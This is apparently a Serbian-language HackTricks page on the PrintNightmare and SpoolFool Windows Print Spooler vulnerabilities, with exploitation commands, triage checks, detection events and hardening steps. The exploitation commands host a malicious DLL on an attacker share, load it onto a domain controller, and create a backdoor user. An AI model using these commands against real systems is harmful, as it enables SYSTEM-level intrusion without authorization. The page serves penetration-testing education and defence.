# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare (RCE/LPE u Windows Print Spooler-u)

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare je zajednički naziv za skup ranjivosti u usluzi Windows **Print Spooler** koje omogućavaju **izvršavanje proizvoljnog koda kao SYSTEM** i, kada je spuler dostupan preko RPC-a, **daljinsko izvršavanje koda (RCE) na kontrolerima domena i serverima datoteka**. Najčešće iskorišćavani CVE-ovi su **CVE-2021-1675** (prvobitno klasifikovan kao LPE) i **CVE-2021-34527** (potpuni RCE). Naknadni problemi kao što su **CVE-2021-34481 („Point & Print“)** i **CVE-2022-21999 („SpoolFool“)** pokazuju da je površina napada i dalje daleko od zatvorene.

Ako tražite **iznuđivanje autentifikacije / prosleđivanje** preko spulera, a ne **RCE/LPE zasnovan na drajverima**, pogledajte [ovu drugu stranicu o zloupotrebi iznuđivanja preko štampača](printers-spooler-service-abuse.md). Ova stranica se fokusira na **učitavanje drajvera / DLL-ova kao SYSTEM**.

Za zasebno prelivanje hipa pri **enumeraciji obrazaca** i ograničenje dostupnosti iz procesa uz administratorska prava i `SeDebugPrivilege`, pogledajte [dužine izlaza koje određuje pozivalac i stringove smeštene od pozadi](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings).<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. Ranjive komponente i CVE-ovi

| Godina | CVE | Kratak naziv | Primitiv | Napomene |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|„PrintNightmare #1”|LPE|Zakrpano u kumulativnom ažuriranju iz juna 2021, ali zaobiđeno pomoću CVE-2021-34527|
|2021|CVE-2021-34527|„PrintNightmare”|RCE/LPE|`AddPrinterDriverEx` omogućava autentifikovanim korisnicima da učitaju DLL drajvera sa udaljenog deljenog resursa; nakon avgusta 2021. to obično zahteva oslabljene smernice Point & Print|
|2021|CVE-2021-34481|„Point & Print”|LPE|Instalacija nepotpisanih drajvera od strane korisnika koji nisu administratori|
|2022|CVE-2022-21999|„SpoolFool“|LPE|Kreiranje proizvoljnih direktorijuma → postavljanje DLL-a – radi nakon zakrpa iz 2021.|

Sve one zloupotrebljavaju jednu od **MS-RPRN / MS-PAR RPC metoda** (`RpcAddPrinterDriver`, `RpcAddPrinterDriverEx`, `RpcAsyncAddPrinterDriver`) ili odnose poverenja unutar **Point & Print**.

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. Tehnike eksploatacije

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 Kompromitovanje udaljenog kontrolera domena (CVE-2021-34527)

Autentifikovani korisnik domena bez **privilegija** može da pokrene proizvoljne DLL-ove kao **NT AUTHORITY\SYSTEM** na udaljenom serveru za štampanje (često kontroleru domena) tako što:

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

Među popularnim PoC-ovima su **CVE-2021-1675.py** (Python/Impacket), **SharpPrintNightmare.exe** (C#) i moduli Benjamina Delpyja `misc::printnightmare / lsa::addsid` u okviru **mimikatz**.

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 Lokalno povećanje privilegija (bilo koja podržana verzija Windowsa, 2021–2024)

Isti API može da se pozove **lokalno** da bi se učitao upravljački program iz `C:\Windows\System32\spool\drivers\x64\3\` i stekle SYSTEM privilegije:

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 Savremena trijaža na zakrpljenim računarima

Na potpuno ažuriranom računaru, javni PrintNightmare PoC-ovi često ne uspevaju jer Windows sada podrazumevano dozvoljava instalaciju upravljačkih programa za štampače **samo administratorima** (`RestrictDriverInstallationToAdministrators=1` od 10. avgusta 2021). Pre nego što pokrenete eksploataciju na cilju, prvo proverite da li je u okruženju vraćena ova bezbednosna promena radi podrške za stare instalacije štampača:<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

Dve najzanimljivije slabe vrednosti su obično:<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

Iz Linuxa brzo proverite da li cilj izlaže relevantne RPC interfejse za štampanje pre pokretanja PoC-a:

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

Neki noviji javno dostupni alati omogućavaju i bezbedniji postupak **provere/listanja** pre slanja DLL-a:

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> Ako kao korisnik sa malo privilegija dobijete `RPC_E_ACCESS_DENIED` (`0x8001011b`), najčešće nailazite na podrazumevano podešavanje uvedeno posle 2021, a ne na grešku u prenosu.

> U Windowsu 11 22H2 i novijim verzijama klijenta, udaljeno štampanje podrazumevano koristi **RPC preko TCP-a** , dok je **RPC preko imenovanih cevi** (`\PIPE\spoolss`) onemogućen, osim ako se izričito ponovo ne omogući. Neki stariji PoC-ovi i beleške iz laboratorija i dalje polaze od toga da je imenovana cev dostupna.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 Zloupotreba Package Point & Print-a u „zakrpljenim“ mrežama

Mnoga poslovna okruženja ostala su **ranjiva zbog smernica** i nakon prvobitnih zakrpa iz 2021, jer su procesi službe za podršku ili servera za štampanje i dalje zahtevali da korisnici koji nisu administratori instaliraju ili ažuriraju upravljačke programe. U praksi, ofanzivni postupak postaje:

- Ako su bezbednosni upiti potpuno onemogućeni, **klasični PrintNightmare sa proizvoljnim DLL-om** i dalje je najkraći put.
- Ako je omogućena opcija `Only use Package Point and Print`, obično treba preći na putanju sa **potpisanim upravljačkim programom koji podržava pakete** , umesto na direktno postavljanje DLL-a.<sup>[[3]](#references)</sup>
- Istraživanje iz 2024. pokazalo je da **`Package Point and Print - Approved servers` samo po sebi nije čvrsta granica poverenja**: ako napadač može da lažira ili preotme razrešavanje imena za jedan odobreni server za štampanje, žrtve i dalje mogu biti preusmerene na zlonamerni server koji zadovoljava provere smernica.<sup>[[4]](#references)</sup>
- Čak i kombinacija ojačavanja UNC-a i nametnutog RPC-a preko SMB-a može biti krhka, jer savremeni klijenti mogu da **pređu na RPC preko TCP-a**.<sup>[[4]](#references)</sup>

Zato se savremeno iskorišćavanje ranjivosti u stilu PrintNightmare često više svodi na **zloupotrebu pravila za primenu štampača u preduzeću** nego na neizmenjeno ponavljanje originalnog PoC-a iz 2021.

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – zaobilaženje ispravki iz 2021.

Microsoft-ove zakrpe iz 2021. blokirale su učitavanje upravljačkih programa sa udaljene lokacije, ali **nisu ojačale dozvole za direktorijume**. SpoolFool zloupotrebljava parametar `SpoolDirectory` da bi napravio proizvoljan direktorijum u okviru `C:\Windows\System32\spool\drivers\`, smestio DLL sa zlonamernim sadržajem i primorao uslugu za štampanje da ga učita:<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> Eksploatacija funkcioniše na potpuno ažuriranim sistemima Windows 7 → Windows 11 i Server 2012R2 → 2022, pre ažuriranja iz februara 2022.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. Otkrivanje i proaktivna pretraga

* **PrintService evidencije** – omogućite kanal *Microsoft-Windows-PrintService/Operational* i pratite **Event ID 316** (dodat/ažuriran upravljački program, obično sadrži nazive DLL datoteka) i kod uspešnih i kod neuspešnih pokušaja. Uparite ga sa **Event ID 808/811** za neuspešna učitavanja sumnjivih modula/upravljačkih programa usluge za štampanje.
* **Sysmon** – `Event ID 7` (učitana slika) ili `11/23` (upisivanje/brisanje datoteke) unutar `C:\Windows\System32\spool\drivers\*` kada je nadređeni proces **spoolsv.exe**.
* **Linija porekla procesa** – aktivirajte upozorenje svaki put kada **spoolsv.exe** pokrene `cmd.exe`, `rundll32.exe`, PowerShell ili bilo koji neočekivani nepotpisani podređeni proces.
* **Mrežna telemetrija** – neočekivano preuzimanje putem SMB-a koje `spoolsv.exe` obavlja sa deljenih resursa pod kontrolom napadača ili neuobičajen RPC saobraćaj za štampače sa servera koji ne bi trebalo da se ponašaju kao serveri za štampanje predstavljaju važne pokazatelje.

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. Ublažavanje i ojačavanje bezbednosti

1. **Instalirajte zakrpe!** – Instalirajte najnovije kumulativno ažuriranje na svakom Windows hostu na kome je instalirana usluga Print Spooler.
2. **Onemogućite uslugu za štampanje tamo gde nije potrebna**, naročito na kontrolerima domena:
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **Blokirajte udaljene veze** , a istovremeno dozvolite lokalno štampanje – grupna politika: `Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`.
4. **Ograničite Point & Print na administratore** postavljanjem:
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Detaljna uputstva potražite u Microsoft KB5005652<sup>[[1]](#references)</sup>
5. Ako poslovni zahtevi nalažu vrednost `RestrictDriverInstallationToAdministrators=0`, smatrajte svako drugo pravilo za štampače samo **delimičnom merom ublažavanja**. U najmanju ruku, dajte prednost **upravljačkim programima koji podržavaju pakete**, omogućite **Koristi samo Package Point and Print** i ograničite **Package Point and Print - odobreni serveri** na izričito navedene servere za štampanje u šumi domena.<sup>[[3]](#references)</sup>
6. **Nemojte vraćati privatnost RPC-a za štampače na slabiju postavku** samo da biste rešili probleme sa mapiranim štampačima. Okruženja u kojima je podešena vrednost `RpcAuthnLevelPrivacyEnabled=0` poništavaju ojačavanje bezbednosti uvedeno radi zaštite od **CVE-2021-1678** i obično zahtevaju dodatnu proveru tokom angažmana.<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. Povezana istraživanja i alati

* Moduli [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules)
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – standardna implementacija Impacket-a sa režimima `-check`, `-list` i `-delete`
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – omotač sa ugrađenom SMB isporukom, podrškom za više ciljeva i režimima `MS-RPRN` / `MS-PAR`
* SharpPrintNightmare (C#) / Invoke-Nightmare (PowerShell)
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – zloupotreba sopstvenog ranjivog upravljačkog programa štampača putem package Point & Print
* SpoolFool: eksploat i opis
* 0patch mikrozakrpe za SpoolFool i druge greške u spuleru

Ako želite da **iznudite autentifikaciju** preko spulera umesto da učitavate upravljački program, pređite na [zloupotrebu usluge spulera štampača](printers-spooler-service-abuse.md).

---

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Microsoft – KB5005652: Upravljanje novim podrazumevanim ponašanjem pri instalaciji upravljačkih programa pomoću Point & Print](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Оливер Љак – SpoolFool: CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – Praktični vodič za PrintNightmare u 2024.](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare još nije gotov](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges – Iskorišćavanje obrnutog inženjeringa, ER 11 (kompletan istraživački PDF)](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
